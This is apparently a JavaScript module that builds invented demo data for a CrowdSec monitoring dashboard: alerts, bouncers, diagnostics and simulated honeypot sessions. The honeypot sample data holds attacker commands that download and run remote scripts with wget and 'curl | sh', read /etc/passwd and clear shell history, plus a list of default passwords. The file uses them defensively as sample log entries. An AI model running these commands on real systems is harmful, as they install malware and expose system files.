import { normalizeAcquisition } from "./acquisition.js";
import { describeSimulation } from "./simulation.js";
import { describeBouncerMetrics, normalizeBouncerMetrics } from "./bouncerMetrics.js";
import { config } from "./config.js";
import { describeHub } from "./hubStatus.js";
import { recordHistory } from "./history.js";
import { seedHoneypotEvents } from "./honeypotLogs.js";
import { seedProtectionHours } from "./investigation.js";

// Sample data for the public demo (DEMO_MODE=true). Everything here is invented:
// addresses come from the benchmark and documentation ranges (198.18.0.0/15,
// 198.51.100.0/24, 203.0.113.0/24), names are made up. The generator is seeded
// by the calendar date, so a restart yields the same data and never duplicates it.
const DAY_MS = 24 * 60 * 60 * 1000;

function hashSeed(text) {
  let hash = 2166136261;
  for (const char of String(text)) hash = Math.imul(hash ^ char.charCodeAt(0), 16777619);
  return hash >>> 0;
}

// mulberry32: small seeded random generator.
export function seededRandom(seed) {
  let state = hashSeed(seed);
  return () => {
    state = (state + 0x6d2b79f5) >>> 0;
    let value = state;
    value = Math.imul(value ^ (value >>> 15), value | 1);
    value ^= value + Math.imul(value ^ (value >>> 7), value | 61);
    return ((value ^ (value >>> 14)) >>> 0) / 4294967296;
  };
}

const pick = (random, list) => list[Math.floor(random() * list.length)];
const dateKey = (ms) => new Date(ms).toISOString().slice(0, 10);

const COUNTRIES = ["CN", "RU", "US", "NL", "DE", "BR", "IN", "VN", "FR", "GB", "KR", "ID"];
const PROVIDERS = ["Example Hosting AS64500", "Sample Cloud AS64501", "Demo Telecom AS64502", "Test Networks AS64503", "Placeholder ISP AS64504"];
const SCENARIOS = ["crowdsecurity/ssh-bf", "crowdsecurity/http-probing", "crowdsecurity/http-crawl-non_statics", "crowdsecurity/http-sensitive-files", "crowdsecurity/http-bad-user-agent", "crowdsecurity/http-cve-probing", "crowdsecurity/port-scan"];

function demoIp(index) {
  return `198.18.${(index * 7) % 250}.${(index * 13 + 5) % 250}`;
}

// ~60 days of alert history (so the trends can compare 30 days with the 30 before) with a slow upward trend and a few new sources and scenarios in the last days.
export function buildDemoHistory(now = Date.now(), days = 60) {
  const alerts = [];
  for (let offset = days - 1; offset >= 0; offset -= 1) {
    const day = dateKey(now - offset * DAY_MS);
    const random = seededRandom(`history-${day}`);
    const perDay = Math.round(14 + (days - offset) * 0.6 + random() * 10);
    for (let n = 0; n < perDay; n += 1) {
      // The pool of sources grows over the month, so "new in this period" has something to show.
      const pool = 60 + (days - offset) * 4;
      const ipIndex = Math.floor(random() * pool);
      const scenario = offset < 5 && random() < 0.15 ? "crowdsecurity/http-cve-probing" : pick(random, SCENARIOS.slice(0, 5));
      const at = new Date(`${day}T00:00:00Z`).getTime() + Math.floor(random() * DAY_MS);
      if (at > now) continue;
      alerts.push({
        id: `demo-history-${day}-${n}`,
        ip: demoIp(ipIndex),
        createdAt: new Date(at).toISOString(),
        scenario,
        country: COUNTRIES[ipIndex % COUNTRIES.length],
        asName: PROVIDERS[ipIndex % PROVIDERS.length],
        count: 1 + Math.floor(random() * 12)
      });
    }
  }
  return alerts;
}

const SSH_CLIENTS = ["SSH-2.0-libssh_0.9.6", "SSH-2.0-Go", "SSH-2.0-paramiko_3.4.0", "SSH-2.0-OpenSSH_8.9", "SSH-2.0-PuTTY_Release_0.80"];
const USERNAMES = ["root", "admin", "ubuntu", "pi", "user", "oracle", "test", "postgres"];
const PASSWORDS = ["123456", "admin", "password", "root", "12345678", "toor", "qwerty", "raspberry", "changeme", "P@ssw0rd"];
const COMMAND_SETS = [
  ["uname -a", "cat /proc/cpuinfo", "free -m"],
  ["cd /tmp; wget http://203.0.113.80/bot.sh; chmod +x bot.sh; ./bot.sh", "rm -f bot.sh"],
  ["ls -la /", "whoami", "cat /etc/passwd"],
  ["curl -s http://198.51.100.77/x.sh | sh", "history -c"],
  ["crontab -l", "ps aux | grep -i miner"]
];

// About two weeks of Cowrie-style honeypot events (logins, commands, downloads).
export function buildDemoHoneypot(now = Date.now(), days = 14) {
  const rows = [];
  for (let offset = days - 1; offset >= 0; offset -= 1) {
    const day = dateKey(now - offset * DAY_MS);
    const random = seededRandom(`honeypot-${day}`);
    const sessions = 3 + Math.floor(random() * 5);
    for (let s = 0; s < sessions; s += 1) {
      const ipIndex = Math.floor(random() * 90);
      const ip = demoIp(ipIndex);
      const country = COUNTRIES[ipIndex % COUNTRIES.length];
      const protocol = random() < 0.8 ? "ssh" : "telnet";
      const session = `demo-${day}-${s}`;
      let at = new Date(`${day}T00:00:00Z`).getTime() + Math.floor(random() * (DAY_MS - 600000));
      const row = (kind, fields = {}) => {
        at += 1000 + Math.floor(random() * 4000);
        rows.push({ key: `${session}-${rows.length}`, tsMs: at, session, ip, country, kind, success: 0, username: "", password: "", text: "", protocol, duration: 0, ...fields });
      };
      if (protocol === "ssh") row("client", { text: pick(random, SSH_CLIENTS) });
      const attempts = 1 + Math.floor(random() * 4);
      const succeeds = random() < 0.45;
      for (let attempt = 0; attempt < attempts; attempt += 1) {
        const ok = succeeds && attempt === attempts - 1;
        row("login", { success: ok ? 1 : 0, username: pick(random, USERNAMES), password: pick(random, PASSWORDS) });
      }
      if (succeeds) {
        const commands = pick(random, COMMAND_SETS);
        for (const command of commands) row("command", { text: command });
        const download = commands.find((command) => /wget|curl/.test(command))?.match(/https?:\/\/\S+/)?.[0];
        if (download) row("download", { text: download.replace(/[;|].*$/, "") });
      }
      row("closed", { duration: Math.round((at - (new Date(`${day}T00:00:00Z`).getTime())) % 240000) / 1000 + 4 });
    }
  }
  // Today's sessions must not lie in the future.
  return rows.filter((row) => row.tsMs <= now);
}

const PROTECTION_HOSTS = ["app.example.net", "cloud.example.net", "git.example.net", "blog.example.net", "status.example.net"];

// Seven days of hourly request counts per hostname, as the proxy access logs would give them.
export function buildDemoProtection(now = Date.now(), days = 7) {
  const hourMs = 60 * 60 * 1000;
  const last = Math.floor(now / hourMs) * hourMs - hourMs;
  const hostRows = [];
  const ipRows = [];
  const crawlerRows = [];
  for (let hour = days * 24 - 1; hour >= 0; hour -= 1) {
    const at = last - hour * hourMs;
    const random = seededRandom(`protection-${at}`);
    const daytime = 0.5 + 0.5 * Math.sin(((new Date(at).getUTCHours() - 6) / 24) * 2 * Math.PI);
    PROTECTION_HOSTS.forEach((hostname, hostIndex) => {
      const processed = Math.round((40 + daytime * 160 + random() * 40) / (1 + hostIndex * 0.6));
      const blocked = Math.round(processed * (0.02 + random() * 0.08));
      hostRows.push({ hourMs: at, hostname, processed, blocked });
      let left = blocked;
      for (let n = 0; n < 4 && left > 0; n += 1) {
        const requests = Math.min(left, 1 + Math.floor(random() * Math.max(1, blocked / 2)));
        left -= requests;
        ipRows.push({ hourMs: at, hostname, ip: demoIp(Math.floor(random() * 80)), requests, blocked: requests });
      }
    });
  }
  // Two IPs that claim to be a known crawler without being one (see fakeCrawlers.js), on the first host.
  for (let hour = 5; hour >= 0; hour -= 1) {
    const at = last - hour * hourMs;
    ipRows.push({ hourMs: at, hostname: PROTECTION_HOSTS[0], ip: demoIp(5), requests: 14, blocked: 0 }, { hourMs: at, hostname: PROTECTION_HOSTS[0], ip: demoIp(12), requests: 3, blocked: 0 });
    crawlerRows.push({ hourMs: at, hostname: PROTECTION_HOSTS[0], ip: demoIp(5), crawler: "Googlebot", requests: 14 }, { hourMs: at, hostname: PROTECTION_HOSTS[0], ip: demoIp(12), crawler: "GPTBot", requests: 3 });
  }
  return { hostRows, ipRows, crawlerRows };
}

export async function seedDemoData(now = Date.now()) {
  if (!config.demoMode) return;
  const protection = buildDemoProtection(now);
  await seedProtectionHours(protection.hostRows, protection.ipRows, protection.crawlerRows);
  await recordHistory(buildDemoHistory(now));
  await seedHoneypotEvents(buildDemoHoneypot(now));
}

// Bouncer list in the shape of `cscli bouncers list -o json`; one is stale on purpose.
export function demoBouncerPayload(now = Date.now()) {
  const ago = (minutes) => new Date(now - minutes * 60 * 1000).toISOString();
  return [
    { name: "firewall-bouncer", type: "crowdsec-firewall-bouncer", version: "v0.0.31", ip_address: "192.0.2.20", last_pull: ago(1), valid: true },
    { name: "nginx-bouncer", type: "crowdsec-nginx-bouncer", version: "v1.0.8", ip_address: "192.0.2.21", last_pull: ago(3), valid: true },
    { name: "old-test-bouncer", type: "crowdsec-custom-bouncer", version: "v0.0.2", ip_address: "192.0.2.99", last_pull: ago(60 * 26), valid: true },
    { name: "crowdsec-map", type: "crowdsec-map", version: "", ip_address: "192.0.2.30", last_pull: ago(120), valid: true },
    { name: "proxy-appsec", type: "crowdsec-appsec", version: "", ip_address: "192.0.2.22", last_pull: null, valid: true }
  ];
}

export function demoAcquisition() {
  return {
    acquisition: {
      "file:/var/log/nginx/access.log": { reads: 18423, parsed: 17990, unparsed: 433, pour: 2210 },
      "file:/var/log/auth.log": { reads: 2307, parsed: 2301, unparsed: 6, pour: 1840 },
      "docker:authelia": { reads: 412, parsed: 0, unparsed: 412 },
      "file:/var/log/zoraxy/zr.log": { reads: 0, parsed: 0, unparsed: 0 }
    }
  };
}

// Example hub items for the demo: installed collections/scenarios/parsers, one outdated, one edited, two own.
export function demoHub() {
  const item = (type, name, state, version) => ({ type, name, state, version });
  const items = [
    item("collections", "crowdsecurity/linux", "up-to-date", "0.2"),
    item("collections", "crowdsecurity/nginx", "up-to-date", "0.2"),
    item("collections", "crowdsecurity/http-cve", "outdated", "2.6"),
    item("scenarios", "crowdsecurity/ssh-bf", "up-to-date", "0.3"),
    item("scenarios", "crowdsecurity/http-probing", "up-to-date", "0.6"),
    item("scenarios", "crowdsecurity/http-crawl-non_statics", "modified", "0.7"),
    item("scenarios", "example/honeypot-contact", "local", "?"),
    item("parsers", "crowdsecurity/nginx-logs", "up-to-date", "1.3"),
    item("parsers", "crowdsecurity/sshd-logs", "up-to-date", "2.8"),
    item("parsers", "example/app-logs", "local", "?")
  ];
  return { items, indexAgeDays: 2 };
}

// Example usage numbers of two bouncers, in the shape of `cscli metrics show bouncers -o json`.
export function demoBouncerMetrics() {
  return {
    bouncers: {
      "example-zoraxy-bouncer": {
        "": { processed: { request: 184230 } },
        CAPI: { dropped: { request: 5120 }, active_decisions: { ip: 9800 } },
        crowdsec: { dropped: { request: 1304 }, active_decisions: { ip: 41 } },
        "lists:example_blocklist": { dropped: { request: 388 }, active_decisions: { ip: 2200 } },
        cscli: { dropped: { request: 12 }, active_decisions: { ip: 3 } }
      },
      "example-firewall-bouncer": {
        "": { processed: { packet: 912000, byte: 301000000 } },
        crowdsec: { dropped: { packet: 2150, byte: 168000 }, active_decisions: { ip: 41 } },
        CAPI: { dropped: { packet: 7600, byte: 590000 }, active_decisions: { ip: 9800 } }
      }
    }
  };
}

// Example: one scenario in simulation mode, waiting for a restart. Nothing can be changed in the demo.
export function demoSimulation() {
  return {
    global: false,
    scenarios: ["crowdsecurity/http-crawl-non_statics"],
    installed: ["crowdsecurity/http-crawl-non_statics", "crowdsecurity/http-probing", "crowdsecurity/ssh-bf"],
    restartPending: true,
    canChange: false
  };
}

// Diagnostics as they could look on a healthy example setup. Marked as demo values.
export function demoDiagnostics(version = "") {
  const simulationExample = describeSimulation({ available: true, ...demoSimulation() });
  const hubExample = describeHub({ available: true, ...demoHub() });
  const metricsExample = describeBouncerMetrics({ available: true, bouncers: normalizeBouncerMetrics(demoBouncerMetrics()) });
  const checks = [
    ["version", "Version and runtime", "info", `v${version || "demo"}, demo mode (no CrowdSec connection)`],
    ["lapi", "CrowdSec LAPI reachable", "ok", "Example: lapi.example answered (HTTP 200)"],
    ["watcher", "LAPI login (alerts)", "ok", "Example: watcher login accepted."],
    ["apiKey", "LAPI API key (decisions)", "ok", "Example: API key accepted."],
    ["docker", "Docker socket and CrowdSec container", "ok", "Example: container crowdsec reachable (simulated in the demo)."],
    ["bouncers", "Bouncers pulling decisions", "warn", "Example: 1 of 3 bouncers has not pulled for a day (old-test-bouncer)."],
    ["bouncerMetrics", "What the bouncers blocked", "info", `Example: ${metricsExample.detail}`, undefined, metricsExample.bouncerMetrics],
    ["honeypot", "Honeypot agent reporting", "ok", "Example: the honeypot agent reported a minute ago."],
    ["acquisition", "Log sources read by CrowdSec", "info", "Example: 4 log sources, 21,142 lines read since CrowdSec started. 2 without parsed lines: docker:authelia, file:/var/log/zoraxy/zr.log. The counters restart with CrowdSec, so quiet logs are normal; a log that is read but never parsed needs a matching parser.", normalizeAcquisition(demoAcquisition())],
    ["hub", "CrowdSec hub (collections, scenarios, parsers)", "warn", `Example: ${hubExample.detail}`, undefined, hubExample.hub],
    ["simulation", "Scenarios in simulation mode", "warn", `Example: ${simulationExample.detail}`, undefined, undefined, undefined, simulationExample.simulation],
    ["logs", "Log files (Investigation)", "info", "Example: no log files in the demo."],
    ["silentHosts", "Proxy hosts delivering logs", "warn", "Example: 1 proxy host did not log a request for more than 48 hours although other hosts did: old-wiki.example.org (71 h). Either nobody visited, or the host no longer writes its access log (Nginx Proxy Manager: check the host's log file and any custom access_log; NPM can write it to the folder log or logs, and both must be mounted). CrowdSec cannot see attacks on a host without a log."],
    ["npmLogs", "Nginx Proxy Manager log folders", "ok", "Example: the map reads one log folder (/host-logs/log, 6 access logs), also reachable as /host-logs/logs; it is counted once. CrowdSec reads all access logs that were written recently."],
    ["npmHosts", "Nginx Proxy Manager hosts without a log", "info", "Example: 1 host has a log file but no log line in the last 7 days: new-app.example.org. Probably nobody has visited yet (a new host looks the same); if it was visited, check the log file. Hosts that are rarely visited can be skipped with PROXY_SILENT_IGNORE."],
    ["data", "Data folder writable", "ok", "Example: data folder writable."],
    ["auth", "Login and actions", "info", "Demo: no login. Delete and allowlist actions are only simulated in your browser."],
    ["settings", "App settings (env file)", "info", "Demo: settings are not kept."],
    ["asn", "ASN lookup (DNS)", "info", "Demo: addresses are examples, no DNS lookup."],
    ["mcp", "AI access (MCP)", "info", "Demo: example tokens and audit log, nothing is connected."],
    ["banNotify", "Ban notifications", "info", "Demo: ban notifications are off."]
  ].map(([id, label, status, detail, sources, hub, bouncerMetrics, simulation]) => ({ id, label, status, detail, ...(sources ? { sources } : {}), ...(hub ? { hub } : {}), ...(bouncerMetrics ? { bouncerMetrics } : {}), ...(simulation ? { simulation } : {}) }));
  const count = (status) => checks.filter((item) => item.status === status).length;
  return { generatedAt: new Date().toISOString(), version, summary: { ok: count("ok"), warn: count("warn"), fail: count("fail"), info: count("info") }, checks };
}

// Sample state of Settings > AI access. Read-only: tokens and switches do nothing in the demo.
export function demoMcpStatus(writeTools = [], settingGroups = [], readTools = [], now = Date.now(), defaultShortcuts = []) {
  const ago = (hours) => new Date(now - hours * 60 * 60 * 1000).toISOString();
  return {
    enabled: true,
    loginMissing: false,
    demoMode: true,
    maxTokens: 10,
    write: { enabled: false, tools: Object.fromEntries(writeTools.map((tool) => [tool, false])), settingGroups: Object.fromEntries(settingGroups.map((group) => [group.id, false])) },
    writeTools,
    read: { tools: Object.fromEntries(readTools.map((tool) => [tool, true])) },
    readTools,
    shortcuts: defaultShortcuts,
    defaultShortcuts,
    maxShortcuts: 20,
    settingGroups,
    actionsEnabled: true,
    oauthEnabled: true,
    crowdsecContainer: true,
    settings: [{ key: "appUrl", group: "", value: "https://map.example.com", envValue: "https://map.example.com", overridden: false }],
    tokens: [
      { id: "demo-token-1", name: "Claude on my phone", level: "read", createdAt: ago(24 * 9), lastUsedAt: ago(3), oauth: true },
      { id: "demo-token-2", name: "Claude Desktop", level: "read", createdAt: ago(24 * 12), lastUsedAt: ago(30) }
    ],
    audit: [
      { at: ago(3), token: "Claude on my phone", tool: "get_stats", args: {}, ok: true },
      { at: ago(3.1), token: "Claude on my phone", tool: "get_decisions", args: { origin: "honeypot", limit: 5 }, ok: true },
      { at: ago(30), token: "Claude Desktop", tool: "get_ip_info", args: { ip: "198.18.7.18" }, ok: true },
      { at: ago(30.2), token: "Claude Desktop", tool: "run_diagnostics", args: {}, ok: true },
      { at: ago(31), token: "Claude Desktop", tool: "ban_ip", args: { ip: "198.18.14.31", duration: "1h" }, ok: false, error: "Actions are switched off" }
    ]
  };
}
